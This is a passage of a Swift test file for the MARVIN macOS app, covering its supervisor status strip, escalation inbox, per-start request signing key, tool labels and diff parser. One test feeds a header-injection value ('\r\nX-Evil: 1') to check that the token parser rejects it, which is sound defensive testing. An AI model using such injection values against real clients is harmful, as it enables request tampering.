        let k = SupervisorStrip.make(status: supStatus(run: "paused", pause: .init(reason: "kill", at: "2026-10-30T14:02:00Z", detail: "aborted a wake with 2 items")), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(k.state, equals: .killed, "killed")
        runner.expect(k.modeLabel, equals: "Paused — wake aborted", "kill label")
        runner.expect(k.detail, equals: "Kill at 14:02 aborted a wake with 2 items", "kill detail")
        let b = SupervisorStrip.make(status: supStatus(run: "paused", pause: .init(reason: "breaker", detail: "3 failed wakes in 10 minutes")), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(b.state, equals: .pausedByFault("breaker"), "breaker")
        runner.expect(b.modeLabel, equals: "Paused — breaker", "breaker label")
        runner.expect(b.tone, equals: .warning, "warning tone carries a glyph")
        runner.expect(b.glyph, equals: "exclamationmark.triangle.fill", "glyph")
        let r = SupervisorStrip.make(status: supStatus(run: "paused", pause: .init(reason: "refusals")), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(r.modeLabel, equals: "Paused — 3 refused calls", "refusals label")
    }
    runner.test("over budget: red meter, raise cap, resume disabled until the cap is above spend") {
        let m = SupervisorStrip.make(status: supStatus(run: "paused", pause: .init(reason: "budget"), spent: 10, cap: 10, level: "reached"), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(m.state, equals: .overBudget, "over budget")
        runner.expect(m.modeLabel, equals: "Paused — daily cap", "label")
        runner.expect(m.detail, equals: "$10.00 / $10 · resets 00:00", "detail")
        runner.expect(m.primary, equals: .resume(enabled: false), "resume disabled")
        runner.expect(m.meter?.level, equals: "reached", "meter level")
        let raised = SupervisorStrip.make(status: supStatus(run: "paused", pause: .init(reason: "budget"), spent: 10, cap: 15, level: "near"), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(raised.primary, equals: .resume(enabled: true), "resume once raised")
    }
    runner.test("near budget keeps the state and colours the meter") {
        let m = SupervisorStrip.make(status: supStatus(spent: 8.4, level: "near"), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(m.state, equals: .shadow, "still shadow")
        runner.expect(m.meter?.level, equals: "near", "near")
    }
    runner.test("stale and failed come from the server's health") {
        let s = SupervisorStrip.make(status: supStatus(health: "stale", queued: 5, lastWake: .init(at: "2026-10-30T13:46:00Z", outcome: "ok")), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(s.state, equals: .stale, "stale")
        runner.expect(s.modeLabel, equals: "Not waking", "label")
        runner.expect(s.detail, equals: "last woke 14m ago · 5 events queued", "detail")
        runner.expect(s.primary, equals: .restart, "restart")
        let f = SupervisorStrip.make(status: supStatus(health: "failed", lastWake: .init(at: "2026-10-30T13:59:00Z", outcome: "failed", error: .init(message: "Wake failed: model overloaded", detail: "529 Overloaded"))), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(f.state, equals: .failed, "failed")
        runner.expect(f.glyph, equals: "xmark.octagon.fill", "failed glyph")
        runner.expect(f.failure?.headline, equals: "Wake failed: model overloaded", "error headline")
        runner.expect(f.primary, equals: .retry, "retry")
    }
    runner.test("disconnected hides numbers; Pause and Kill stay enabled") {
        let m = SupervisorStrip.make(status: supStatus(run: "waking"), feedConnected: false, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(m.state, equals: .disconnected, "disconnected")
        runner.expect(m.detail, equals: "status unknown — reconnecting", "no stale numbers")
        runner.expect(m.meter == nil, "meter hidden")
        runner.expect(m.controlsEnabled, equals: true, "pause/kill enabled")
        runner.expect(m.itemsEnabled, equals: false, "items disabled")
    }
    runner.test("token unavailable wins over everything") {
        let m = SupervisorStrip.make(status: nil, feedConnected: true, tokenError: "/tmp/x/supervisor/token", now: supNow, timeZone: supUTC)
        runner.expect(m.state, equals: .tokenUnavailable, "token")
        runner.expect(m.modeLabel, equals: "Can't control supervisor", "label")
        runner.expect(m.failure?.headline, equals: "MARVIN couldn't read the supervisor token", "notice")
        runner.expect(m.failure?.detail, equals: "/tmp/x/supervisor/token", "path")
        runner.expect(m.itemsEnabled, equals: false, "items read-only")
    }
    runner.test("state announcements are worded, not 'warning'") {
        let a = SupervisorStrip.make(status: supStatus(), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        let b = SupervisorStrip.make(status: supStatus(run: "paused", pause: .init(reason: "budget"), spent: 10, cap: 10, level: "reached"), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect(SupervisorStrip.announcement(from: a.state, to: b.state), equals: "Supervisor paused: daily cap reached", "budget")
        runner.expect(SupervisorStrip.announcement(from: a.state, to: .failed), equals: "Supervisor wake failed", "failed")
        runner.expect(SupervisorStrip.announcement(from: a.state, to: a.state) == nil, "no change, no announcement")
    }
}

private func supItem(_ id: String, session: String?, at: String, kind: String = "confirm", rank: Int = 0,
                     title: String? = nil, actions: [SupervisorInboxItem.Action] = []) -> SupervisorInboxItem {
    SupervisorInboxItem(id: id, createdAt: at, sessionId: session, tabTitle: title, kind: kind,
                        escalatedBecause: .init(code: "human-only", label: "Only you can push"),
                        actions: actions, burstRank: rank)
}

runner.suite("supervisor-inbox-layout") {
    runner.test("per tab the oldest is a card and the rest collapse to +N more") {
        let items = [
            supItem("b", session: "s1", at: "2026-10-30T13:02:00Z", rank: 1),
            supItem("a", session: "s1", at: "2026-10-30T13:01:00Z", rank: 0),
            supItem("c", session: "s1", at: "2026-10-30T13:03:00Z", rank: 2),
            supItem("d", session: "s2", at: "2026-10-30T13:00:00Z"),
        ]
        let l = SupervisorInboxLayout(items: items, expandedTabs: [])
        runner.expect(l.byTab["s1"]?.shown.map(\.id) ?? [], equals: ["a"], "oldest shown")
        runner.expect(l.byTab["s1"]?.hiddenCount, equals: 2, "+2 more")
        runner.expect(l.byTab["s2"]?.hiddenCount, equals: 0, "single")
        runner.expect(l.total, equals: 4, "header counts all items")
        let open = SupervisorInboxLayout(items: items, expandedTabs: ["s1"])
        runner.expect(open.byTab["s1"]?.shown.map(\.id) ?? [], equals: ["a", "b", "c"], "expanded in age order")
    }
    runner.test("tabless rows: guardrails first, then oldest") {
        let items = [
            supItem("n", session: nil, at: "2026-10-30T13:00:00Z", kind: "new-tab"),
            supItem("g", session: nil, at: "2026-10-30T13:05:00Z", kind: "guardrail"),
            supItem("x", session: "s1", at: "2026-10-30T13:01:00Z"),
        ]
        let l = SupervisorInboxLayout(items: items, expandedTabs: [])
        runner.expect(l.tabless.map(\.id), equals: ["g", "n"], "guardrail sorts first")
        runner.expect(l.sessionIds, equals: ["s1"], "tabs with items")
    }
    runner.test("only open items are laid out") {
        var resolved = supItem("r", session: "s1", at: "2026-10-30T13:00:00Z")
        resolved = SupervisorInboxItem(id: resolved.id, createdAt: resolved.createdAt, sessionId: "s1", kind: "confirm",
                                       escalatedBecause: resolved.escalatedBecause, state: "resolved")
        runner.expect(SupervisorInboxLayout(items: [resolved], expandedTabs: []).total, equals: 0, "resolved dropped")
    }
}

runner.suite("supervisor-act-chips") {
    let deny = SupervisorInboxItem.Action(id: "deny", label: "Deny", role: "refuse", recommended: true)
    let push = SupervisorInboxItem.Action(id: "allow", label: "Allow push", role: "consent", requiresExpanded: true)
    let dismiss = SupervisorInboxItem.Action(id: "dismiss", label: "Dismiss", role: "dismiss")
    runner.test("collapsed outward act: its chip is replaced by Review act…") {
        let c = SupervisorActChips(actions: [deny, push, dismiss], expanded: false)
        runner.expect(c.chips.map(\.label), equals: ["Deny"], "only the safe chip")
        runner.expect(c.showReviewAct, equals: true, "review gate")
        runner.expect(c.menu.map(\.label), equals: ["Dismiss"], "dismiss in the menu")
        runner.expect(c.primaryId, equals: "deny", "recommended is the one primary")
    }
    runner.test("expanded: the act chip appears; still never a default") {
        let c = SupervisorActChips(actions: [deny, push], expanded: true)
        runner.expect(c.chips.map(\.label), equals: ["Deny", "Allow push"], "recommended first")
        runner.expect(c.showReviewAct, equals: false, "gate open")
    }
    runner.test("accessibility actions are exactly the visible chips") {
        let collapsed = SupervisorActChips(actions: [deny, push], expanded: false)
        runner.expect(collapsed.accessibilityActionNames, equals: ["Deny", "Show full act"], "no hidden act offered")
        let expanded = SupervisorActChips(actions: [deny, push], expanded: true)
        runner.expect(expanded.accessibilityActionNames, equals: ["Deny", "Allow push"], "both once shown")
    }
    runner.test("a recommended act is listed first even when the server lists it second") {
        let open = SupervisorInboxItem.Action(id: "open", label: "Open tab", role: "consent", recommended: true)
        let edit = SupervisorInboxItem.Action(id: "edit", label: "Edit…", role: "edit")
        runner.expect(SupervisorActChips(actions: [edit, open], expanded: false).chips.map(\.id), equals: ["open", "edit"], "order")
    }
}

runner.suite("supervisor-delegation-and-ledger-glyphs") {
    runner.test("each level has a glyph and a one-line consequence") {
        runner.expect(SupervisorDelegation.off.glyph, equals: "circle.dashed", "off")
        runner.expect(SupervisorDelegation.observe.glyph, equals: "eye", "observe")
        runner.expect(SupervisorDelegation.answerQuestions.glyph, equals: "questionmark.bubble", "questions")
        runner.expect(SupervisorDelegation.answerConfirms.glyph, equals: "checkmark.shield", "confirms")
        runner.expect(SupervisorDelegation.observe.consequence, equals: "Reads and escalates; never acts", "consequence")
        runner.expect(SupervisorDelegation.answerQuestions.spoken, equals: "answer questions", "spoken value")
    }
    runner.test("ledger decisions never rely on colour alone") {
        runner.expect(SupervisorLedgerGlyph.for(decision: "act", actor: "supervisor"), equals: "checkmark.circle.fill", "act")
        runner.expect(SupervisorLedgerGlyph.for(decision: "escalate", actor: "supervisor"), equals: "hand.raised.fill", "escalate")
        runner.expect(SupervisorLedgerGlyph.for(decision: nil, actor: "user"), equals: "person.fill", "user")
        runner.expect(SupervisorLedgerGlyph.for(decision: nil, actor: "runtime"), equals: "gearshape", "runtime")
    }
}

runner.suite("supervisor-announcer") {
    runner.test("first load announces once; arrivals are coalesced with names") {
        var a = SupervisorAnnouncer()
        let first = [supItem("a", session: "s1", at: "x", title: "fix-flags"), supItem("b", session: "s2", at: "x", title: "docs-site")]
        runner.expect(a.note(open: first), equals: "2 escalations waiting", "first load")
        runner.expect(a.note(open: first) == nil, "nothing new")
        let more = first + [supItem("c", session: "s3", at: "x", title: "billing"), supItem("d", session: nil, at: "x")]
        runner.expect(a.note(open: more), equals: "2 new escalations: billing, supervisor", "coalesced with names")
    }
    runner.test("a burst is announced once by count") {
        var a = SupervisorAnnouncer()
        _ = a.note(open: [])
        let burst = (0..<12).map { supItem("i\($0)", session: "s\($0)", at: "x", title: "t\($0)") }
        runner.expect(a.note(open: burst), equals: "12 escalations waiting", "count not names")
    }
    runner.test("a resolved item leaving is not an arrival") {
        var a = SupervisorAnnouncer()
        _ = a.note(open: [supItem("a", session: "s1", at: "x", title: "fix-flags")])
        runner.expect(a.note(open: []) == nil, "leaving is silent here")
    }
}

runner.suite("a message written while a turn runs") {
    runner.test("what the engine did with it") {
        let answer = { (status: Int, body: String) in SteeredMessage.answer(status: status, body: Data(body.utf8)) }
        runner.expect(answer(202, #"{"injected":true,"code":"injected-into-turn"}"#), equals: .injected, "the running turn has it")
        runner.expect(answer(202, #"{"queued":true,"depth":1}"#), equals: .queued, "it waits")
        runner.expect(answer(200, ""), equals: .started, "a turn of its own, so it is not sent again")
        for status in [403, 409, 500, 503] {
            runner.expect(answer(status, #"{"error":"no","code":"posture-widening"}"#) == nil, "\(status) is not taken")
        }
    }
    runner.test("one that was not taken goes where the user can send it") {
        runner.expect(SteeredMessage.place("fix it", draft: "", turnRuns: true), equals: .queue, "the end of the turn sends it")
        runner.expect(SteeredMessage.place("fix it", draft: "", turnRuns: true, status: 500), equals: .composer("fix it"), "one the engine could not keep stays with the user")
        runner.expect(SteeredMessage.place("fix it", draft: "", turnRuns: true, status: 503), equals: .queue, "a busy engine is asked again")
        runner.expect(SteeredMessage.place("fix it", draft: " \n", turnRuns: false), equals: .composer("fix it"), "back in the input field")
        runner.expect(SteeredMessage.place("fix it", draft: "and this", turnRuns: false),
                      equals: .composer("fix it\n\nand this"), "what was typed meanwhile stays")
    }
}

runner.suite("the user's key") {
    let request = { (method: String, url: String) -> URLRequest in
        var r = URLRequest(url: URL(string: url)!)
        r.httpMethod = method
        return r
    }
    let sent = { (key: UserKey, method: String, url: String) -> String? in
        key.sign(request(method, url), port: 3130).value(forHTTPHeaderField: UserKey.header)
    }
    let confirm = "http://127.0.0.1:3130/api/confirm"
    // What a child that is handed the key reads, and what `ps` shows of it.
    let started = { (key: UserKey) -> (read: String, arguments: [String]) in
        let p = Process(), out = Pipe()
        p.executableURL = URL(fileURLWithPath: "/bin/sh")
        p.arguments = ["-c", "cat"]
        p.standardOutput = out
        key.handOver(to: p)
        try? p.run()
        let read = String(decoding: out.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
        p.waitUntilExit()
        return (read, p.arguments ?? [])
    }

    runner.test("the engine reads the key the requests carry, one per start") {
        let key = UserKey()
        runner.expect(sent(key, "POST", confirm) == nil, "none before an engine was started")
        let first = started(key)
        let carried = sent(key, "POST", confirm) ?? ""
        runner.expect(carried.count, equals: 64, "32 bytes")
        runner.expect(first.read, equals: carried + "\n", "one whole line")
        runner.expect(first.arguments.last ?? "", equals: UserKey.argument, "the engine is told to expect it")
        runner.expect(!first.arguments.contains { $0.contains(carried) }, "the key itself is no argument")
        runner.expect(started(key).read != first.read, "a new one for the next engine")
        runner.expect(sent(key, "POST", confirm) != carried, "and the old one is not sent again")
    }

    runner.test("the key goes only to the engine's own address") {
        let key = UserKey()
        _ = started(key)
        // `localhost` can also mean ::1, where another program could listen.
        for url in ["http://localhost:3130/api/confirm", "http://127.0.0.1:3000/api/confirm", "http://example.invalid:3130/api/confirm",
                    "http://[::1]:3130/api/confirm", "https://127.0.0.1:3130/api/confirm"] {
            runner.expect(sent(key, "POST", url) == nil, url)
        }
        runner.expect(sent(key, "GET", confirm) == nil, "a read needs none")
        for config in [UserKey.session.configuration, UserKey.streamSession.configuration] {
            runner.expect(config.urlCache == nil && config.connectionProxyDictionary?.isEmpty == true,
                          "no cache on disk, no proxy")
        }
        runner.expect(UserKey.streamSession.configuration.timeoutIntervalForRequest, equals: 0, "a turn may be silent for long")
    }

    runner.test("every request of the app goes out where one that changes something is signed") {
        // The first asks another server, the second also calls without a key on purpose.
        let others: Set = ["UpdateService.swift", "LiveCheck.swift"]
        let app = EngineSource.root.appendingPathComponent("macos/MARVIN")
        let files = ((try? FileManager.default.contentsOfDirectory(at: app, includingPropertiesForKeys: nil)) ?? [])
            .filter { $0.pathExtension == "swift" && !others.contains($0.lastPathComponent) }
        runner.expect(files.count > 100, "the app's sources are there")
        let sends = try! NSRegularExpression(pattern: #"\.(data|bytes|upload|download)\(\s*for:|\b(data|upload|download|webSocket)Task\(|URLSession\(configuration|URLSessionConfiguration\."#)
        var found: [String] = []
        for file in files {
            let text = (try? String(contentsOf: file, encoding: .utf8)) ?? ""
            for line in text.components(separatedBy: "\n") where !line.trimmingCharacters(in: .whitespaces).hasPrefix("//") {
                guard sends.firstMatch(in: line, range: NSRange(line.startIndex..., in: line)) != nil,
                      !line.contains("(for: UserKey.signed("), !line.contains("(for: signed(request))") else { continue }
                found.append("\(file.lastPathComponent): \(line.trimmingCharacters(in: .whitespaces))")
            }
        }
        runner.expect(found, equals: [], "use UserKey.send, or UserKey.signed for a stream")
    }
    runner.test("the app calls its engine by number, never by a name another program could answer to") {
        let mac = EngineSource.root.appendingPathComponent("macos")
        var found: [String] = []
        for target in ["MARVIN", "MARVINLogic"] {
            let all = FileManager.default.enumerator(at: mac.appendingPathComponent(target), includingPropertiesForKeys: nil)
            while let file = all?.nextObject() as? URL {
                guard file.pathExtension == "swift", let text = try? String(contentsOf: file, encoding: .utf8) else { continue }
                // The preview shows a project's own development server, which may have any address.
                // A `file://` link may name its host, which is never called.
                if ["PreviewPaneView.swift", "LinkTarget.swift"].contains(file.lastPathComponent) { continue }
                for line in text.split(separator: "\n") where line.contains("localhost") && !line.contains("\"browser\", \"web\", \"localhost\"") {
                    found.append("\(file.lastPathComponent): \(line.trimmingCharacters(in: .whitespaces))")
                }
            }
        }
        runner.expect(found, equals: [], "one address, http://127.0.0.1")
        let config = (try? String(contentsOf: mac.appendingPathComponent("MARVIN/ServerConfig.swift"), encoding: .utf8)) ?? ""
        runner.expect(config.contains("http://127.0.0.1:\\(port)"), "where it is written")
    }
}

runner.suite("external-answer-dismissal") {
    runner.test("an answer from elsewhere closes the pending sheet with a note") {
        let n = ExternalAnswer.note(toolUseId: "q1", pending: ["q1", "q2"], responding: [], answeredBy: "supervisor")
        runner.expect(n?.text, equals: "Answered by the supervisor", "supervisor")
        runner.expect(n?.bySupervisor, equals: true, "flag")
        runner.expect(ExternalAnswer.note(toolUseId: "q1", pending: ["q1"], responding: [], answeredBy: "user")?.text, equals: "Answered elsewhere by you", "user elsewhere")
        runner.expect(ExternalAnswer.note(toolUseId: "q1", pending: ["q1"], responding: [], answeredBy: nil)?.text, equals: "Answered elsewhere", "unknown")
        runner.expect(ExternalAnswer.note(toolUseId: "q1", pending: ["q1"], responding: [], answeredBy: "external")?.text, equals: "Answered by another program", "not the user")
    }
    runner.test("our own answer, or one not pending here, makes no note") {
        runner.expect(ExternalAnswer.note(toolUseId: "q1", pending: ["q1"], responding: ["q1"], answeredBy: "user") == nil, "own answer in flight")
        runner.expect(ExternalAnswer.note(toolUseId: "zz", pending: ["q1"], responding: [], answeredBy: "user") == nil, "not ours")
    }
    runner.test("after an external answer the item is gone, so answering it is impossible") {
        var pending = ["q1", "q2"]
        let note = ExternalAnswer.apply(toolUseId: "q1", pending: &pending, responding: [], answeredBy: "supervisor")
        runner.expect(pending, equals: ["q2"], "removed in the same transition")
        runner.expect(note?.text, equals: "Answered by the supervisor", "note")
        runner.expect(ExternalAnswer.canAnswer("q1", pending: pending), equals: false, "no second answer")
    }
}

runner.suite("posture-revision-sync") {
    runner.test("adopt an API-set posture once, when its revision is newer than ours") {
        var seen = PostureRevisionLedger()
        runner.expect(seen.shouldAdopt(sessionId: "s1", revision: 3, source: "supervisor"), equals: true, "new revision")
        seen.mark("s1", revision: 3)
        runner.expect(seen.shouldAdopt(sessionId: "s1", revision: 3, source: "supervisor"), equals: false, "already adopted")
        runner.expect(seen.shouldAdopt(sessionId: "s1", revision: 4, source: "user"), equals: true, "a later user API change too")
        runner.expect(seen.shouldAdopt(sessionId: "s2", revision: nil, source: nil), equals: false, "never used the route")
        runner.expect(seen.echo(for: "s1"), equals: 3, "echo what was adopted")
        runner.expect(seen.echo(for: "s9") == nil, "nothing to echo")
    }
    runner.test("persists and survives a round trip; never goes backwards") {
        var seen = PostureRevisionLedger()
        seen.mark("s1", revision: 5)
        seen.mark("s1", revision: 2)
        let back = PostureRevisionLedger.decode(seen.jsonString)
        runner.expect(back.echo(for: "s1"), equals: 5, "monotonic, persisted")
    }
    runner.test("the API posture is laid over the local one, keeping what the API does not set") {
        let local = SessionPosture(personality: "ultron", executorModel: "claude-opus-5-5", advisorModel: "claude-fable-5-1",
                                   permissionStrategy: "full", mode: "agent", thinkingMode: "max", advisorThinkingMode: "high")
        let wire = SessionPostureWire(model: "claude-sonnet-5-5", permissionStrategy: "gated", thinkingMode: "medium", mode: "plan")
        let p = PostureRevisionLedger.adopt(wire, over: local)
        runner.expect(p.permissionStrategy, equals: "gated", "strategy")
        runner.expect(p.mode, equals: "plan", "mode")
        runner.expect(p.executorModel, equals: "claude-sonnet-5-5", "model")
        runner.expect(p.advisorModel, equals: "claude-fable-5-1", "advisor kept")
        runner.expect(p.advisorThinkingMode, equals: "high", "advisor effort kept")
        runner.expect(p.personality, equals: "ultron", "voice kept")
        let planning = SessionPostureWire(model: "claude-fable-5-1", executorModel: "claude-haiku-5-5",
                                          advisorModel: "claude-fable-5-1", mode: "plan")
        runner.expect(PostureRevisionLedger.adopt(planning, over: local).executorModel,
                      equals: "claude-haiku-5-5", "in Plan the tab's own model, not the advisor's")
    }
}

runner.suite("supervisor-autonomy-stats") {
    let bar = SupervisorStatus.Bar(minProposals: 20, minAgreement: 0.9)
    runner.test("the bar is shown, never enforced") {
        let below = SupervisorStatsLine(stats: .init(proposals: 16, agreed: 15, agreementRate: 0.9375), bar: bar)
        runner.expect(below.text, equals: "16 proposals · 94 % like yours · not enough yet", "line")
        runner.expect(below.belowBar, equals: true, "below on count")
        let above = SupervisorStatsLine(stats: .init(proposals: 24, agreed: 23, agreementRate: 0.958), bar: bar)
        runner.expect(above.belowBar, equals: false, "above")
        runner.expect(above.text, equals: "24 proposals · 96 % like yours", "enough")
        runner.expect(SupervisorStatsLine(stats: nil, bar: bar).text, equals: "No proposals yet", "none yet")
        runner.expect(SupervisorStatsLine.advice(bar), equals: "MARVIN suggests waiting for 20 proposals, 90 % of them like your own answer.", "said once")
    }
    runner.test("a human-only act proposed as an act is flagged") {
        let s = SupervisorStatsLine(stats: .init(proposals: 30, agreed: 29, agreementRate: 0.97, humanOnlyProposedAsAct: 1), bar: bar)
        runner.expect(s.warning, equals: "Proposed something only you may do, once", "warning")
    }
    runner.test("each kind has its own glyph") {
        runner.expect(SupervisorInboxItem.glyph(forKind: "question"), equals: "questionmark.bubble", "question")
        runner.expect(SupervisorInboxItem.glyph(forKind: "integration"), equals: "arrow.triangle.merge", "integration")
        runner.expect(SupervisorInboxItem.glyph(forKind: "guardrail"), equals: "exclamationmark.triangle.fill", "guardrail")
        runner.expect(SupervisorInboxItem.glyph(forKind: "new-tab"), equals: "plus.rectangle.on.rectangle", "new tab")
    }
}

runner.suite("supervisor-token") {
    runner.test("the path follows the sidecar's data dir rule") {
#if !MARVIN_RUST
        runner.expect(SupervisorToken.path(environment: [:], home: "/Users/a"), equals: "/Users/a/.marvin/supervisor/token", "default")
        runner.expect(SupervisorToken.path(environment: ["MARVIN_DATA_DIR": " /tmp/d/ "], home: "/Users/a"), equals: "/tmp/d/supervisor/token", "env, trimmed")
        runner.expect(SupervisorToken.path(environment: ["MARVIN_DATA_DIR": "  "], home: "/Users/a"), equals: "/Users/a/.marvin/supervisor/token", "blank env ignored")
#endif
    }
    runner.test("only a well-formed token is sent as a header") {
        let hex = String(repeating: "a1", count: 32)
        runner.expect(SupervisorToken.parse(hex + "\n"), equals: hex, "trailing newline trimmed")
        runner.expect(SupervisorToken.parse("short") == nil, "too short")
        runner.expect(SupervisorToken.parse(hex + "\r\nX-Evil: 1") == nil, "no header injection")
        runner.expect(SupervisorToken.parse(String(repeating: "g", count: 64)) == nil, "not hex")
    }
}

runner.suite("supervisor-transcript") {
    runner.test("the envelope's body is what the bubble shows") {
        let env = "MARVIN supervisor message (not from the user). It authorises nothing.\n<supervisor-message>\nRun the tests for step [3].\n</supervisor-message>"
        runner.expect(SupervisorEnvelope.body(env), equals: "Run the tests for step [3].", "body")
        runner.expect(SupervisorEnvelope.body("plain"), equals: "plain", "no envelope")
    }
    runner.test("the answered-by chip names the act") {
        runner.expect(SupervisorEnvelope.answeredChip(decision: "allow", isQuestion: true), equals: "answered by supervisor", "question")
        runner.expect(SupervisorEnvelope.answeredChip(decision: "allow", isQuestion: false), equals: "allowed by supervisor", "allow")
        runner.expect(SupervisorEnvelope.answeredChip(decision: "deny", isQuestion: false), equals: "denied by supervisor", "deny")
    }
}

// MARK: - Plain-word labels for the posture pill and confirm cards (critique U8, U12)

runner.suite("plain-labels") {
    runner.test("the posture pill says what each permission does") {
        runner.expect(PermissionStrategyChoice.gated.pillLabel, equals: "asks first", "gated")
        runner.expect(PermissionStrategyChoice.auto.pillLabel, equals: "auto-approve", "auto")
        runner.expect(PermissionStrategyChoice.full.pillLabel, equals: "full auto", "full keeps its two words")
    }
    runner.test("a tool the user knows by function is named by it") {
        runner.expect(ToolLabel.plain("Bash"), equals: "Shell command", "Bash")
        runner.expect(ToolLabel.plain("Edit"), equals: "Edit file", "Edit")
        runner.expect(ToolLabel.plain("MultiEdit"), equals: "Edit file", "MultiEdit")
        runner.expect(ToolLabel.plain("Write"), equals: "Write file", "Write")
        runner.expect(ToolLabel.plain("NotebookEdit"), equals: "Edit notebook", "NotebookEdit")
        runner.expect(ToolLabel.plain("ExitPlanMode"), equals: "Plan", "ExitPlanMode is the plan, not a tool")
        runner.expect(ToolLabel.plain("AskUserQuestion"), equals: "Question", "AskUserQuestion")
        runner.expect(ToolLabel.plain("WebFetch"), equals: "Fetch web page", "WebFetch")
        runner.expect(ToolLabel.plain("Agent"), equals: "Subagent", "Agent")
        runner.expect(ToolLabel.plain("Task"), equals: "Subagent", "Task")
    }
    runner.test("an MCP tool reads server then tool, without the prefix") {
        runner.expect(ToolLabel.plain("mcp__playwright__browser_click"), equals: "playwright · browser click", "server and tool")
        runner.expect(ToolLabel.plain("mcp__my-tools__item_add"), equals: "my-tools · item add", "hyphenated server")
        runner.expect(ToolLabel.plain("mcp__lonely"), equals: "lonely", "no tool segment")
    }
    runner.test("MARVIN's own tools have plain names") {
        runner.expect(ToolLabel.plain("mcp__marvin-control__worktree_merge"), equals: "Merge a worktree's branch", "a merge")
        runner.expect(ToolLabel.plain("mcp__marvin-graph__graph_save_result"), equals: "Code graph: save result", "the graph's by their server")
        runner.expect(ToolLabel.plain("mcp__marvin-control__moon_rise"), equals: "marvin-control · moon rise", "a new one as it comes")
        runner.expect(ToolLabel.plain("mcp__other__worktree_merge"), equals: "other · worktree merge", "another server's tool is not taken for ours")
        for (server, file) in [("control", "followups/src/control_tools"), ("graph", "graph/src/tools"), ("memory", "notes/src/tools/memory"), ("backlog", "notes/src/tools/backlog")] {
            let text = (try? String(contentsOf: EngineSource.root.appendingPathComponent("rust/\(file).json"), encoding: .utf8)) ?? ""
            let tools = SupervisorJSON.parse(Data(text.utf8))?.list.compactMap { $0["name"].text } ?? []
            runner.expect(!tools.isEmpty, "\(server): the engine's list is read")
            runner.expect(tools.filter { ToolLabel.own("mcp__marvin-\(server)__\($0)") == nil }, equals: [], "\(server): each has words")
        }
        let act = SupervisorAct(summary: "mcp__marvin-control__worktree_merge (a server MARVIN did not register)", toolName: "mcp__marvin-control__worktree_merge", input: supJSON(#"{"slug":"a"}"#))
        runner.expect(act.words { _ in nil }, equals: "mcp__marvin-control__worktree_merge (a server MARVIN did not register)", "a card of the supervisor keeps the engine's word on a borrowed name")
        runner.expect(ToolLabel.plain("mcp__marvin-control__worktree_merge", foreign: true), equals: "marvin-control · worktree merge", "a borrowed name gets no plain words")
        runner.expect(ToolLabel.plain("Bash", foreign: true), equals: "Shell command", "a tool of no server is what it is")
        runner.expect(ToolLabel.foreignNote("mcp__marvin-control__worktree_merge", foreign: true) ?? "", equals: "The server “marvin-control” runs this tool. It is not part of MARVIN.", "and it is said")
        runner.expect(ToolLabel.foreignNote("mcp__marvin-control__worktree_merge", foreign: false) == nil, "not of MARVIN's own")
        runner.expect(ToolLabel.foreignNote("mcp__other__a", foreign: nil) == nil && ToolLabel.foreignNote("Bash", foreign: true) == nil, "nothing is made up")
        runner.expect(PendingConfirmInfo(turnId: "t", toolUseId: "u", toolName: "mcp__marvin-control__worktree_merge", userOnly: true).toolLabel, equals: "marvin-control · worktree merge", "in a row: it may be borrowed")
    }
    runner.test("a graph tool of an older conversation is still readable, and nothing in the app names one") {
        let table = (try? String(contentsOf: EngineSource.root.appendingPathComponent("rust/graph/src/names.rs"), encoding: .utf8)) ?? ""
        let list = table.components(separatedBy: "FORMER: [").last?.components(separatedBy: "\n];").first ?? ""
        let former = list.matches(of: #/(?:now|gone)\(\s*"(graph_[a-z_]+)"/#).map { String($0.1) }
        runner.expect(former.count, equals: 10, "the engine's list is read")
        runner.expect(former.filter { ToolLabel.own("mcp__marvin-graph__\($0)")?.hasPrefix("Code graph: ") != true }, equals: [], "each has words")
        let files = ["MARVIN", "MARVINLogic"].flatMap { (try? FileManager.default.contentsOfDirectory(at: EngineSource.root.appendingPathComponent("macos/\($0)"), includingPropertiesForKeys: nil)) ?? [] }
        let text = files.map { (try? String(contentsOf: $0, encoding: .utf8)) ?? "" }.joined()
        runner.expect(text.count > 1_000_000, "the app's files were read")
        runner.expect(former.filter(text.contains), equals: [], "no advice to use one")
    }
    runner.test("an unknown name is shown as given, never blank") {
        runner.expect(ToolLabel.plain("SomethingNew"), equals: "SomethingNew", "unknown passes through")
        runner.expect(ToolLabel.plain(""), equals: "Tool", "empty falls back")
    }
}

// MARK: - Unified diff parser (critique U16: one renderer for both diff surfaces)

runner.suite("unified-diff") {
    let simple = """
    diff --git a/Sources/A.swift b/Sources/A.swift
    index 3a9c1f2..b84e07d 100644
    --- a/Sources/A.swift
    +++ b/Sources/A.swift
    @@ -4,4 +4,5 @@ struct A {
         let id: UUID
    -    let cost: Double
    +    let cost: Decimal
    +    let model: String
         let turns: Int
    @@ -20,3 +21,3 @@ struct A {
         }
    -    --- not a header
    +    +++ not a header either
         }

    """
    runner.test("a modified file parses into hunks with line numbers") {
        let d = UnifiedDiff.parse(simple)
        runner.expect(d != nil, "parses")
        runner.expect(d?.oldPath, equals: "Sources/A.swift", "old path")
        runner.expect(d?.newPath, equals: "Sources/A.swift", "new path")
        runner.expect(d?.hunks.count, equals: 2, "two hunks")
        runner.expect(d?.hunks[0].header, equals: "@@ -4,4 +4,5 @@ struct A {", "header kept verbatim")
        let l = d?.hunks[0].lines ?? []
        runner.expect(l.map(\.kind), equals: [.context, .removed, .added, .added, .context], "kinds")
        runner.expect(l[0].oldNumber, equals: 4, "context old number")
        runner.expect(l[0].newNumber, equals: 4, "context new number")
        runner.expect(l[1].oldNumber, equals: 5, "removed has an old number")
        runner.expect(l[1].newNumber == nil, "removed has no new number")
        runner.expect(l[2].newNumber, equals: 5, "added has a new number")
        runner.expect(l[2].oldNumber == nil, "added has no old number")
